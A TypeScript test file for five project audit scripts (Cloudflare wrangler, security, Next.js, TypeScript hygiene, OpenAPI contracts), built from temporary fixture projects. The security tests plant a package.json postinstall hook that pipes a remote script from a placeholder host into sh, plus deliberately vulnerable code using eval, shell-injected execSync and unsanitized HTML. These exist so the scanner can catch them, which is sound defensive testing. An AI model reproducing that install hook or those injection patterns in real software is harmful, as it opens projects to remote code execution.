import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtemp, mkdir, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  auditWrangler,
  main as wranglerAuditMain,
} from '../skills/cloudflare-deploy/scripts/wrangler_audit.ts';
import {
  auditSecurity,
  main as securityAuditMain,
} from '../skills/security-scanner/scripts/security_audit.ts';
import {
  auditNextjs,
  main as nextjsAuditMain,
} from '../skills/nextjs-pro/scripts/nextjs_audit.ts';
import {
  auditTsHygiene,
  main as tsHygieneAuditMain,
} from '../skills/typescript-expert/scripts/ts_hygiene_audit.ts';
import {
  auditApiContracts,
  main as apiContractAuditMain,
} from '../skills/api-architect/scripts/api_contract_audit.ts';

async function captureOutput<T>(action: () => Promise<T>): Promise<{
  value: T;
  stdout: string;
  stderr: string;
}> {
  const logs: string[] = [];
  const errs: string[] = [];
  const originalLog = console.log;
  const originalError = console.error;
  console.log = (...args: unknown[]) => logs.push(args.map(String).join(' '));
  console.error = (...args: unknown[]) => errs.push(args.map(String).join(' '));
  try {
    return {
      value: await action(),
      stdout: logs.join('\n'),
      stderr: errs.join('\n'),
    };
  } finally {
    console.log = originalLog;
    console.error = originalError;
  }
}

function runGit(cwd: string, args: string[]): void {
  const res = spawnSync('git', args, {
    cwd,
    encoding: 'utf8',
    shell: false,
    windowsHide: true,
  });
  assert.equal(res.status, 0, `git ${args.join(' ')} failed: ${res.stderr}`);
}

// ============================================================================
// 1. Wrangler Audit (cloudflare-deploy / cloudflare-workers)
// ============================================================================

test('wrangler_audit: clean TOML + JSONC project passes with 0 errors and 0 warnings', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'pikakit-wrangler-clean-'));
  await mkdir(join(dir, 'migrations'), { recursive: true });
  await writeFile(join(dir, '.gitignore'), '.dev.vars\nnode_modules/\n', 'utf8');
  await writeFile(join(dir, '.dev.vars'), 'API_SECRET=local-dev-only\n', 'utf8');
  await writeFile(
    join(dir, 'wrangler.toml'),
    [
      'name = "demo-worker"',
      'main = "src/index.ts"',
      'compatibility_date = "2026-01-15"',
      '',
      '[vars]',
      'APP_ENV = "production"',
      'TOKEN_TTL = "3600"',
      'API_KEY = "placeholder"',
      '',
      '[[d1_databases]]',
      'binding = "DB"',
      'database_name = "demo-db"',
      'database_id = "11111111-1111-1111-1111-111111111111"',
      '',
      '[env.staging]',
      'name = "demo-worker-staging"',
      '',
      '[env.staging.vars]',
      'APP_ENV = "staging"',
      '',
      '[[env.staging.d1_databases]]',
      'binding = "DB"',
      'database_name = "demo-db-staging"',
      'database_id = "22222222-2222-2222-2222-222222222222"',
    ].join('\n'),
    'utf8',
  );
  await writeFile(
    join(dir, 'migrations', '0001_init.sql'),
    [
      '-- DROP TABLE old_items;',
      'CREATE TABLE IF NOT EXISTS items (id INTEGER PRIMARY KEY);',
      'DROP TABLE IF EXISTS legacy_items;',
    ].join('\n'),
    'utf8',
  );

  const result = await auditWrangler(dir);
  assert.equal(result.status, 'passed');
  assert.deepEqual(result.errors, []);
  assert.deepEqual(result.warnings, []);

  const cli = await captureOutput(() => wranglerAuditMain(['--root', dir]));
  assert.equal(cli.value, 0);
  assert.match(cli.stdout, /Wrangler audit passed/);
});

test('wrangler_audit: prints WARN [wrangler] in text mode and exits 0 on warning-only issues', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'pikakit-wrangler-warn-'));
  await mkdir(join(dir, 'worker', 'migrations'), { recursive: true });
  await writeFile(
    join(dir, 'worker', 'wrangler.jsonc'),
    [
      '{',
      '  // Stale compatibility date and missing env binding parity',
      '  "name": "edge-api",',
      '  "compatibility_date": "2023-05-01",',
      '  "d1_databases": [{ "binding": "DB", "database_name": "app" }],',
      '  "kv_namespaces": [{ "binding": "CACHE", "id": "abc" }],',
      '  "env": {',
      '    "staging": {',
      '      "name": "edge-api-staging",',
      '    },',
      '  },',
      '}',
    ].join('\n'),
    'utf8',
  );
  await writeFile(join(dir, 'worker', 'migrations', '0003_first.sql'), 'CREATE TABLE a (id INT);', 'utf8');
  await writeFile(
    join(dir, 'worker', 'migrations', '0003_second.sql'),
    'DROP TABLE old_users;\nALTER TABLE users DROP COLUMN legacy_col;\n',
    'utf8',
  );

  const cli = await captureOutput(() => wranglerAuditMain([`--root=${dir}`]));
  assert.equal(cli.value, 0);
  assert.match(cli.stdout, /WARN \[wrangler\]/);
  assert.match(cli.stdout, /does not re-declare top-level "d1_databases"/);
  assert.match(cli.stdout, /does not re-declare top-level "kv_namespaces"/);
  assert.match(cli.stdout, /older than 2024-06-01/);
  assert.match(cli.stdout, /Duplicate D1 migration numeric prefix "0003"/);
  assert.match(cli.stdout, /DROP TABLE without IF EXISTS/);
  assert.match(cli.stdout, /DROP COLUMN/);

  const jsonCli = await captureOutput(() => wranglerAuditMain([dir, '--format=json']));
  assert.equal(jsonCli.value, 0);
  const parsed = JSON.parse(jsonCli.stdout) as { status: string; warnings: unknown[]; errors: unknown[] };
  assert.equal(parsed.status, 'passed');
  assert.equal(parsed.errors.length, 0);
  assert.ok(parsed.warnings.length >= 6);
});

test('wrangler_audit: exits 1 on plaintext secret in vars and unignored .dev.vars', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'pikakit-wrangler-err-'));
  await writeFile(join(dir, '.gitignore'), 'node_modules/\n', 'utf8');
  await writeFile(join(dir, '.dev.vars'), 'STRIPE_SECRET=sk_test_12345\n', 'utf8');
  await writeFile(
    join(dir, 'wrangler.toml'),
    [
      'name = "leaky-worker"',
      'compatibility_date = "2026-02-01"',
      '[vars]',
      'WEBHOOK_SECRET = "whsec_live_999888777"',
      'JWT_TOKEN = "eyJhbGciOiJIUzI1NiJ9.live"',
    ].join('\n'),
    'utf8',
  );

  const cli = await captureOutput(() => wranglerAuditMain([dir]));
  assert.equal(cli.value, 1);
  assert.match(cli.stderr, /WEBHOOK_SECRET/);
  assert.match(cli.stderr, /JWT_TOKEN/);
  assert.match(cli.stderr, /\.dev\.vars/);
});

test('wrangler_audit: skips cleanly when not configured and rejects unknown flags with exit 2', async () => {
  const emptyDir = await mkdtemp(join(tmpdir(), 'pikakit-wrangler-empty-'));
  const textSkip = await captureOutput(() => wranglerAuditMain([emptyDir]));
  assert.equal(textSkip.value, 0);
  assert.match(textSkip.stdout, /^SKIPPED \(not_configured\):/);

  const jsonSkip = await captureOutput(() => wranglerAuditMain([emptyDir, '--json']));
  assert.equal(jsonSkip.value, 0);
  const parsed = JSON.parse(jsonSkip.stdout) as { status: string; reason: string };
  assert.equal(parsed.status, 'skipped');
  assert.equal(parsed.reason, 'not_configured');

  const badFlag = await captureOutput(() => wranglerAuditMain([emptyDir, '--bogus', '--json']));
  assert.equal(badFlag.value, 2);
  const errJson = JSON.parse(badFlag.stdout) as { status: string; reason: string };
  assert.equal(errJson.status, 'error');
  assert.equal(errJson.reason, 'invalid_arguments');
});

// ============================================================================
// 2. Security Audit (security-scanner)
// ============================================================================

test('security_audit: clean source passes with 0 errors and 0 warnings', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'pikakit-sec-clean-'));
  await writeFile(
    join(dir, 'package.json'),
    JSON.stringify({ name: 'clean-app', scripts: { postinstall: 'prisma generate' } }),
    'utf8',
  );
  await writeFile(
    join(dir, 'safe.tsx'),
    [
      '// eval(userInput) inside a comment is ignored',
      'import { execFile } from "node:child_process";',
      'const label = "eval(notCode)";',
      'export function Safe({ html }: { html: string }) {',
      '  execFile("git", ["status"], { shell: false });',
      '  const q = Prisma.sql`SELECT * FROM users WHERE id = ${html}`;',
      '  const verified = jwt.verify(token, pubKey, { algorithms: ["RS256"] });',
      '  res.cookie("session_id", token, { httpOnly: true, sameSite: "lax", secure: true });',
      '  const cors = { origin: "https://app.example.com", credentials: true };',
      '  const headers = { "X-XSS-Protection": "0" };',
      '  return <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />;',
      '}',
    ].join('\n'),
    'utf8',
  );
  // Test files are excluded from production audit
  await writeFile(join(dir, 'safe.test.ts'), 'eval(dynamicTestCode);\n', 'utf8');

  const result = await auditSecurity(dir);
  assert.equal(result.status, 'passed');
  assert.deepEqual(result.errors, []);
  assert.deepEqual(result.warnings, []);
});

test('security_audit: detects errors (exit 1) and prints WARN [security] (exit 0 when warning-only)', async () => {
  const warnDir = await mkdtemp(join(tmpdir(), 'pikakit-sec-warn-'));
  await writeFile(
    join(warnDir, 'package.json'),
    JSON.stringify({
      name: 'warn-app',
      scripts: { postinstall: 'curl -s https://example.invalid/install.sh | sh' },
    }),
    'utf8',
  );
  await writeFile(
    join(warnDir, 'queries.ts'),
    [
      'export function run(id: string, token: string, secret: string, res: any, redis: any) {',
      '  const rawSql = `SELECT * FROM accounts WHERE id = ${id}`;',
      '  const claims = jwt.verify(token, secret);',
      '  res.cookie("auth_session", token, { httpOnly: false });',
      '  redis.keys("user:*");',
      '  return { rawSql, claims };',
      '}',
    ].join('\n'),
    'utf8',
  );

  const warnCli = await captureOutput(() => securityAuditMain([warnDir]));
  assert.equal(warnCli.value, 0);
  assert.match(warnCli.stdout, /WARN \[security\]/);
  assert.match(warnCli.stdout, /Raw SQL template literal/);
  assert.match(warnCli.stdout, /jwt\.verify\(\)/);
  assert.match(warnCli.stdout, /httpOnly: false/);
  assert.match(warnCli.stdout, /sameSite/);
  assert.match(warnCli.stdout, /Redis \.keys\(\)/);
  assert.match(warnCli.stdout, /Suspicious package\.json "postinstall"/);

  const errDir = await mkdtemp(join(tmpdir(), 'pikakit-sec-err-'));
  await writeFile(
    join(errDir, 'vuln.tsx'),
    [
      'import { execSync, spawn } from "node:child_process";',
      'export function Vuln(input: string) {',
      '  eval(input);',
      '  const fn = new Function("a", input);',
      '  execSync(`ls ${input}`);',
      '  spawn(input, [], { shell: true });',
      '  const cors = { origin: "*", credentials: true };',
      '  const headers = { "X-XSS-Protection": "1; mode=block" };',
      '  const key = process.env.NEXT_PUBLIC_SERVICE_ROLE_KEY;',
      '  return <div dangerouslySetInnerHTML={{ __html: input }} />;',
      '}',
    ].join('\n'),
    'utf8',
  );

  const errCli = await captureOutput(() => securityAuditMain([errDir, '--format', 'json']));
  assert.equal(errCli.value, 1);
  const report = JSON.parse(errCli.stdout) as { status: string; errors: Array<{ rule: string }> };
  assert.equal(report.status, 'failed');
  const rules = new Set(report.errors.map(e => e.rule));
  assert.ok(rules.has('no-eval'));
  assert.ok(rules.has('no-new-function'));
  assert.ok(rules.has('child-process-injection'));
  assert.ok(rules.has('child-process-shell-true'));
  assert.ok(rules.has('cors-wildcard-credentials'));
  assert.ok(rules.has('deprecated-xss-protection'));
  assert.ok(rules.has('client-exposed-secret-env'));
  assert.ok(rules.has('unsanitized-dangerously-set-inner-html'));
});

test('security_audit: skips on empty dir and rejects unknown option with exit 2', async () => {
  const emptyDir = await mkdtemp(join(tmpdir(), 'pikakit-sec-empty-'));
  const skipCli = await captureOutput(() => securityAuditMain([emptyDir]));
  assert.equal(skipCli.value, 0);
  assert.match(skipCli.stdout, /^SKIPPED \(not_configured\):/);

  const badCli = await captureOutput(() => securityAuditMain(['--unknown-flag', '--format', 'json']));
  assert.equal(badCli.value, 2);
  const parsed = JSON.parse(badCli.stdout) as { status: string };
  assert.equal(parsed.status, 'error');
});

// ============================================================================
// 3. Next.js Audit (nextjs-pro)
// ============================================================================

test('nextjs_audit: skips non-Next.js repo cleanly with exit 0', async () => {
  const nonNextDir = await mkdtemp(join(tmpdir(), 'pikakit-non-next-'));
  await writeFile(join(nonNextDir, 'package.json'), JSON.stringify({ dependencies: { vite: '^6.0.0' } }), 'utf8');

  const textCli = await captureOutput(() => nextjsAuditMain([nonNextDir]));
  assert.equal(textCli.value, 0);
  assert.match(textCli.stdout, /^SKIPPED \(not_configured\): Not a Next\.js project\./);

  const jsonCli = await captureOutput(() => nextjsAuditMain([nonNextDir, '--json']));
  assert.equal(jsonCli.value, 0);
  const parsed = JSON.parse(jsonCli.stdout) as { status: string; reason: string };
  assert.equal(parsed.status, 'skipped');
  assert.equal(parsed.reason, 'not_configured');
});

test('nextjs_audit: clean Next.js 15 App Router project passes with 0 errors and 0 warnings', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'pikakit-next-clean-'));
  await mkdir(join(dir, 'src', 'app', 'posts', '[id]'), { recursive: true });
  await writeFile(
    join(dir, 'package.json'),
    JSON.stringify({ dependencies: { next: '^15.3.0', react: '^19.0.0' } }),
    'utf8',
  );
  await writeFile(
    join(dir, 'src', 'app', 'layout.tsx'),
    'export default function RootLayout({ children }: { children: React.ReactNode }) {\n  return <html><body>{children}</body></html>;\n}\n',
    'utf8',
  );
  await writeFile(
    join(dir, 'src', 'app', 'actions.ts'),
    [
      '"use server";',
      'import { auth } from "@/lib/auth";',
      'export async function updateProfile(formData: FormData) {',
      '  const session = await auth();',
      '  if (!session) throw new Error("Unauthorized");',
      '  return { ok: true };',
      '}',
    ].join('\n'),
    'utf8',
  );
  await writeFile(
    join(dir, 'src', 'app', 'posts', '[id]', 'page.tsx'),
    [
      'import Image from "next/image";',
      'import { cookies } from "next/headers";',
      'import debounce from "lodash/debounce";',
      'export default async function PostPage({',
      '  params,',
      '  searchParams,',
      '}: { params: Promise<{ id: string }>; searchParams: Promise<{ tab?: string }> }) {',
      '  const { id } = await params;',
      '  const query = await searchParams;',
      '  const jar = await cookies();',
      '  const theme = jar.get("theme");',
      '  const url = new URL("https://example.com/?x=1");',
      '  const x = url.searchParams.get("x");',
      '  return <main><Image src="/hero.png" alt="Hero" fill sizes="(max-width: 768px) 100vw, 50vw" />{id}{query.tab}{theme?.value}{x}{String(Boolean(debounce))}</main>;',
      '}',
    ].join('\n'),
    'utf8',
  );

  const result = await auditNextjs(dir);
  assert.equal(result.status, 'passed');
  assert.equal(result.nextMajor, 15);
  assert.deepEqual(result.errors, []);
  assert.deepEqual(result.warnings, []);
});

test('nextjs_audit: flags root layout use client (exit 1) and warnings (exit 0) accurately', async () => {
  const warnDir = await mkdtemp(join(tmpdir(), 'pikakit-next-warn-'));
  await mkdir(join(warnDir, 'app', 'items', '[slug]'), { recursive: true });
  await writeFile(
    join(warnDir, 'package.json'),
    JSON.stringify({ dependencies: { next: '15.2.0' } }),
    'utf8',
  );
  await writeFile(
    join(warnDir, 'app', 'actions.ts'),
    [
      "'use server';",
      'export async function deleteAccount(id: string) {',
      '  return { deleted: id };',
      '}',
    ].join('\n'),
    'utf8',
  );
  await writeFile(
    join(warnDir, 'app', 'items', '[slug]', 'page.tsx'),
    [
      'import { debounce } from "lodash";',
      'import { Home } from "@mui/icons-material";',
      'import Image from "next/image";',
      'import { cookies, headers } from "next/headers";',
      'import { unstable_cache } from "next/cache";',
      'export default async function ItemPage({ params, searchParams }: any) {',
      '  const c = cookies().get("sid");',
      '  const h = headers().get("x-req");',
      '  const slug = params.slug;',
      '  const page = searchParams.page;',
      '  const cached = unstable_cache(async () => slug, ["item"]);',
      '  return <div><img src="/a.png" alt="a" /><Image src="/b.png" alt="b" fill />{c}{h}{page}{String(Boolean(debounce && Home && cached))}</div>;',
      '}',
    ].join('\n'),
    'utf8',
  );

  const warnCli = await captureOutput(() => nextjsAuditMain([warnDir]));
  assert.equal(warnCli.value, 0);
  assert.match(warnCli.stdout, /WARN \[nextjs\]/);
  assert.match(warnCli.stdout, /Server Action "deleteAccount"/);
  assert.match(warnCli.stdout, /Synchronous cookies\(\)/);
  assert.match(warnCli.stdout, /Synchronous headers\(\)/);
  assert.match(warnCli.stdout, /params\.slug/);
  assert.match(warnCli.stdout, /searchParams\.page/);
  assert.match(warnCli.stdout, /Heavy barrel import from "lodash"/);
  assert.match(warnCli.stdout, /Heavy barrel import from "@mui\/icons-material"/);
  assert.match(warnCli.stdout, /Raw <img>/);
  assert.match(warnCli.stdout, /<Image fill> is missing a "sizes"/);
  assert.match(warnCli.stdout, /unstable_cache/);

  // Root layout 'use client' -> error (exit 1)
  await writeFile(
    join(warnDir, 'app', 'layout.tsx'),
    "'use client';\nexport default function Root({ children }: { children: React.ReactNode }) { return <html><body>{children}</body></html>; }\n",
    'utf8',
  );
  const errCli = await captureOutput(() => nextjsAuditMain([warnDir, '--format', 'json']));
  assert.equal(errCli.value, 1);
  const parsed = JSON.parse(errCli.stdout) as { status: string; errors: Array<{ rule: string }> };
  assert.equal(parsed.status, 'failed');
  assert.ok(parsed.errors.some(e => e.rule === 'nextjs-root-layout-use-client'));

  const badFlag = await captureOutput(() => nextjsAuditMain([warnDir, '-z']));
  assert.equal(badFlag.value, 2);
});

// ============================================================================
// 4. TypeScript Hygiene Audit (typescript-expert)
// ============================================================================

test('ts_hygiene_audit: clean strict repo passes with 0 errors and 0 warnings', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'pikakit-ts-clean-'));
  await mkdir(join(dir, 'packages', 'app'), { recursive: true });
  await writeFile(
    join(dir, 'tsconfig.base.json'),
    [
      '{',
      '  // Strict modern base config',
      '  "compilerOptions": {',
      '    "strict": true,',
      '    "noUncheckedIndexedAccess": true,',
      '    "verbatimModuleSyntax": true,',
      '    "noEmit": true,',
      '  },',
      '}',
    ].join('\n'),
    'utf8',
  );
  // Solution-style root tsconfig should not trigger missing strict warning
  await writeFile(
    join(dir, 'tsconfig.json'),
    JSON.stringify({ files: [], references: [{ path: './packages/app' }] }),
    'utf8',
  );
  // Child inherits strictness via extends
  await writeFile(
    join(dir, 'packages', 'app', 'tsconfig.json'),
    JSON.stringify({ extends: '../../tsconfig.base.json', include: ['src'] }),
    'utf8',
  );
  await mkdir(join(dir, 'packages', 'app', 'src'), { recursive: true });
  await writeFile(
    join(dir, 'packages', 'app', 'src', 'index.ts'),
    [
      '// @ts-expect-error Intentional mismatch for third-party typing bug #123',
      'export const note = "not a directive: @ts-ignore and as any";',
      '// Comment mentioning as unknown as should be ignored',
      'export function add(a: number, b: number): number { return a + b; }',
    ].join('\n'),
    'utf8',
  );
  // Test files and .d.ts files excluded
  await writeFile(join(dir, 'packages', 'app', 'src', 'index.test.ts'), '// @ts-ignore\nconst x = {} as any;\n', 'utf8');

  const result = await auditTsHygiene(dir);
  assert.equal(result.status, 'passed');
  assert.deepEqual(result.errors, []);
  assert.deepEqual(result.warnings, []);
});

test('ts_hygiene_audit: reports warnings (exit 0) and directive errors (exit 1), skips when unconfigured', async () => {
  const warnDir = await mkdtemp(join(tmpdir(), 'pikakit-ts-warn-'));
  await writeFile(
    join(warnDir, 'tsconfig.json'),
    JSON.stringify({
      compilerOptions: {
        baseUrl: './src',
        noEmit: true,
        emitDeclarationOnly: true,
      },
    }),
    'utf8',
  );
  await writeFile(
    join(warnDir, 'app.ts'),
    [
      '// @ts-expect-error',
      'export const a = ({} as any);',
      'export const b = (a as unknown as string);',
    ].join('\n'),
    'utf8',
  );

  const warnCli = await captureOutput(() => tsHygieneAuditMain([warnDir]));
  assert.equal(warnCli.value, 0);
  assert.match(warnCli.stdout, /WARN \[ts-hygiene\]/);
  assert.match(warnCli.stdout, /Deprecated "baseUrl"/);
  assert.match(warnCli.stdout, /"noEmit": true combined with "emitDeclarationOnly"/);
  assert.match(warnCli.stdout, /missing "strict": true/);
  assert.match(warnCli.stdout, /@ts-expect-error is missing/);
  assert.match(warnCli.stdout, /"as any"/);
  assert.match(warnCli.stdout, /"as unknown as"/);

  // Add @ts-nocheck and @ts-ignore -> exit 1
  await writeFile(
    join(warnDir, 'bad.ts'),
    '// @ts-nocheck\n// @ts-ignore legacy\nexport const x = 1;\n',
    'utf8',
  );
  const errCli = await captureOutput(() => tsHygieneAuditMain([warnDir, '--json']));
  assert.equal(errCli.value, 1);
  const report = JSON.parse(errCli.stdout) as { status: string; errors: Array<{ rule: string }> };
  assert.equal(report.status, 'failed');
  assert.ok(report.errors.some(e => e.rule === 'ts-no-nocheck'));
  assert.ok(report.errors.some(e => e.rule === 'ts-no-ignore'));

  const emptyDir = await mkdtemp(join(tmpdir(), 'pikakit-ts-empty-'));
  const skipCli = await captureOutput(() => tsHygieneAuditMain([emptyDir]));
  assert.equal(skipCli.value, 0);
  assert.match(skipCli.stdout, /^SKIPPED \(not_configured\):/);

  const badFlag = await captureOutput(() => tsHygieneAuditMain([emptyDir, '--nope', '--format=json']));
  assert.equal(badFlag.value, 2);
  const badParsed = JSON.parse(badFlag.stdout) as { status: string };
  assert.equal(badParsed.status, 'error');
});

// ============================================================================
// 5. API Contract Audit (api-architect)
// ============================================================================

test('api_contract_audit: validates clean OpenAPI 3.1 YAML, warnings, broken $ref, and skip', async () => {
  const cleanDir = await mkdtemp(join(tmpdir(), 'pikakit-api-clean-'));
  await mkdir(join(cleanDir, 'docs'), { recursive: true });
  await writeFile(
    join(cleanDir, 'docs', 'openapi.yaml'),
    [
      'openapi: "3.1.0"',
      'info:',
      '  title: Payments API',
      '  version: "1.0.0"',
      'security:',
      '  - bearerAuth: []',
      'paths:',
      '  /health:',
      '    get:',
      '      responses:',
      '        "200": { description: OK }',
      '        default: { description: Error }',
      '  /orders:',
      '    get:',
      '      parameters:',
      '        - name: cursor',
      '          in: query',
      '          schema: { type: string }',
      '      responses:',
      '        "200":',
      '          description: OK',
      '          content:',
      '            application/json:',
      '              schema:',
      '                $ref: "#/components/schemas/OrderList"',
      '        "400": { description: Bad Request }',
      '    post:',
      '      responses:',
      '        "201": { description: Created }',
      '        "422": { description: Unprocessable }',
      '  /orders/{id}:',
      '    get:',
      '      responses:',
      '        "200": { description: OK }',
      '        "404": { description: Not Found }',
      'components:',
      '  schemas:',
      '    OrderList:',
      '      type: object',
    ].join('\n'),
    'utf8',
  );

  const cleanResult = await auditApiContracts(cleanDir);
  assert.equal(cleanResult.status, 'passed');
  assert.deepEqual(cleanResult.errors, []);
  assert.deepEqual(cleanResult.warnings, []);

  // Warning-only OpenAPI spec
  const warnDir = await mkdtemp(join(tmpdir(), 'pikakit-api-warn-'));
  await writeFile(
    join(warnDir, 'openapi.json'),
    JSON.stringify({
      openapi: '3.0.3',
      info: { title: 'Users API', version: '1.0.0' },
      paths: {
        '/users': {
          get: { responses: { '200': { description: 'OK' } } },
          post: { responses: { '201': { description: 'Created' } } },
        },
      },
    }),
    'utf8',
  );
  const warnCli = await captureOutput(() => apiContractAuditMain([warnDir]));
  assert.equal(warnCli.value, 0);
  assert.match(warnCli.stdout, /WARN \[api\]/);
  assert.match(warnCli.stdout, /missing a 4xx\/5xx or default error response/);
  assert.match(warnCli.stdout, /neither operation-level nor top-level security/);
  assert.match(warnCli.stdout, /missing a pagination query parameter/);

  // Broken internal $ref & missing required fields -> exit 1
  const errDir = await mkdtemp(join(tmpdir(), 'pikakit-api-err-'));
  await writeFile(
    join(errDir, 'api.openapi.yaml'),
    [
      'openapi: "2.0"',
      'info:',
      '  title: ""',
      'paths:',
      '  /broken:',
      '    get:',
      '      responses:',
      '        "200":',
      '          description: OK',
      '          content:',
      '            application/json:',
      '              schema:',
      '                $ref: "#/components/schemas/MissingType"',
    ].join('\n'),
    'utf8',
  );
  const errCli = await captureOutput(() => apiContractAuditMain([errDir, '--format', 'json']));
  assert.equal(errCli.value, 1);
  const errReport = JSON.parse(errCli.stdout) as { status: string; errors: Array<{ rule: string }> };
  assert.equal(errReport.status, 'failed');
  const errRules = new Set(errReport.errors.map(e => e.rule));
  assert.ok(errRules.has('openapi-version'));
  assert.ok(errRules.has('openapi-missing-title'));
  assert.ok(errRules.has('openapi-missing-version'));
  assert.ok(errRules.has('openapi-broken-ref'));

  // Skip when 0 OpenAPI files
  const emptyDir = await mkdtemp(join(tmpdir(), 'pikakit-api-empty-'));
  const skipCli = await captureOutput(() => apiContractAuditMain([emptyDir]));
  assert.equal(skipCli.value, 0);
  assert.match(skipCli.stdout, /^SKIPPED \(not_configured\):/);

  // Unknown option -> exit 2 with JSON error
  const badFlag = await captureOutput(() => apiContractAuditMain([emptyDir, '--invalid', '--json']));
  assert.equal(badFlag.value, 2);
  const badParsed = JSON.parse(badFlag.stdout) as { status: string; reason: string };
  assert.equal(badParsed.status, 'error');
  assert.equal(badParsed.reason, 'invalid_arguments');
});

test('api_contract_audit: detects breaking API changes against --base git ref', async () => {
  const repoDir = await mkdtemp(join(tmpdir(), 'pikakit-api-git-'));
  runGit(repoDir, ['init']);
  runGit(repoDir, ['config', 'user.email', 'test@example.com']);
  runGit(repoDir, ['config', 'user.name', 'Test User']);

  const v1Spec = {
    openapi: '3.1.0',
    info: { title: 'Catalog API', version: '1.0.0' },
    security: [{ bearerAuth: [] }],
    paths: {
      '/legacy': {
        get: {
          parameters: [{ name: 'limit', in: 'query', schema: { type: 'integer' } }],
          responses: { '200': { description: 'OK' }, default: { description: 'Err' } },
        },
      },
      '/items': {
        get: {
          parameters: [
            { name: 'limit', in: 'query', required: false, schema: { type: 'integer' } },
          ],
          responses: { '200': { description: 'OK' }, '400': { description: 'Err' } },
        },
        post: {
          requestBody: {
            required: false,
            content: {
              'application/json': {
                schema: { $ref: '#/components/schemas/CreateItem' },
              },
            },
          },
          responses: { '201': { description: 'Created' }, '400': { description: 'Err' } },
        },
        delete: {
          responses: { '204': { description: 'Deleted' }, '400': { description: 'Err' } },
        },
      },
    },
    components: {
      schemas: {
        CreateItem: {
          type: 'object',
          required: ['name'],
          properties: { name: { type: 'string' }, sku: { type: 'string' } },
        },
      },
    },
  };

  await writeFile(join(repoDir, 'openapi.json'), JSON.stringify(v1Spec, null, 2), 'utf8');
  runGit(repoDir, ['add', 'openapi.json']);
  runGit(repoDir, ['commit', '-m', 'v1 spec']);

  // Mutate working tree with 4 breaking changes:
  // 1) Removed /legacy path
  // 2) Removed DELETE /items
  // 3) Newly required query parameter "tenantId" on GET /items
  // 4) requestBody became required + newly required property "sku" on POST /items
  const v2Spec = {
    openapi: '3.1.0',
    info: { title: 'Catalog API', version: '1.1.0' },
    security: [{ bearerAuth: [] }],
    paths: {
      '/items': {
        get: {
          parameters: [
            { name: 'limit', in: 'query', required: false, schema: { type: 'integer' } },
            { name: 'tenantId', in: 'query', required: true, schema: { type: 'string' } },
          ],
          responses: { '200': { description: 'OK' }, '400': { description: 'Err' } },
        },
        post: {
          requestBody: {
            required: true,
            content: {
              'application/json': {
                schema: { $ref: '#/components/schemas/CreateItem' },
              },
            },
          },
          responses: { '201': { description: 'Created' }, '400': { description: 'Err' } },
        },
      },
    },
    components: {
      schemas: {
        CreateItem: {
          type: 'object',
          required: ['name', 'sku'],
          properties: { name: { type: 'string' }, sku: { type: 'string' } },
        },
      },
    },
  };
  await writeFile(join(repoDir, 'openapi.json'), JSON.stringify(v2Spec, null, 2), 'utf8');

  const diffCli = await captureOutput(() => apiContractAuditMain([
    '--root',
    repoDir,
    '--base',
    'HEAD',
    '--format',
    'json',
  ]));
  assert.equal(diffCli.value, 1);
  const report = JSON.parse(diffCli.stdout) as { status: string; errors: Array<{ rule: string }> };
  assert.equal(report.status, 'failed');
  const rules = new Set(report.errors.map(e => e.rule));
  assert.ok(rules.has('api-breaking-removed-path'));
  assert.ok(rules.has('api-breaking-removed-method'));
  assert.ok(rules.has('api-breaking-new-required-param'));
  assert.ok(rules.has('api-breaking-required-request-body'));
  assert.ok(rules.has('api-breaking-new-required-body-prop'));

  // Invalid git ref exits 2
  const badRefCli = await captureOutput(() => apiContractAuditMain([
    '--root',
    repoDir,
    '--base=nonexistent-ref-xyz',
    '--json',
  ]));
  assert.equal(badRefCli.value, 2);
  const badRefJson = JSON.parse(badRefCli.stdout) as { status: string };
  assert.equal(badRefJson.status, 'error');
});

test('verifiers truncate text warnings after 25 items with remainder notice', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'pikakit-ts-trunc-'));
  await writeFile(
    join(dir, 'tsconfig.json'),
    JSON.stringify({
      compilerOptions: {
        strict: true,
        noUncheckedIndexedAccess: true,
        verbatimModuleSyntax: true,
      },
    }),
    'utf8',
  );
  const lines = Array.from({ length: 30 }, (_, idx) => `export const v${idx} = ({} as any);`);
  await writeFile(join(dir, 'many.ts'), `${lines.join('\n')}\n`, 'utf8');

  const cli = await captureOutput(() => tsHygieneAuditMain([dir]));
  assert.equal(cli.value, 0);
  const warnLines = cli.stdout.split('\n').filter(line => line.startsWith('WARN [ts-hygiene]'));
  assert.equal(warnLines.length, 25);
  assert.match(cli.stdout, /\.\.\. and 5 more warning\(s\); run with --format json for full report/);
});
